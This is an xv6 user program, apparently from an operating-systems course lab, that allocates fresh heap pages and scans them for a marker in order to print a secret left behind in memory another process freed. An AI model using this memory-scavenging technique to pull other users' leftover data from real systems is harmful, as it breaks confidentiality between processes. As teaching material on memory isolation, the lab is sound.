#include "kernel/types.h"
#include "kernel/riscv.h"
#include "user/user.h"

#define DATASIZE (64 * PGSIZE)

static int
matches(char *p, const char *marker)
{
  for(int i = 0; marker[i] != '\0'; i++){
    if(p[i] != marker[i])
      return 0;
  }

  return 1;
}

int
main(int argc, char *argv[])
{
  char marker[] = "This may help.";
  char *memory = sbrk(DATASIZE);

  if(memory == (char *)-1){
    fprintf(2, "attack: sbrk failed\n");
    exit(1);
  }

  for(int i = 0; i <= DATASIZE - 16; i++){
    if(matches(memory + i, marker)){
      printf("%s\n", memory + i + 16);
      exit(0);
    }
  }

  fprintf(2, "attack: secret not found\n");
  exit(1);
}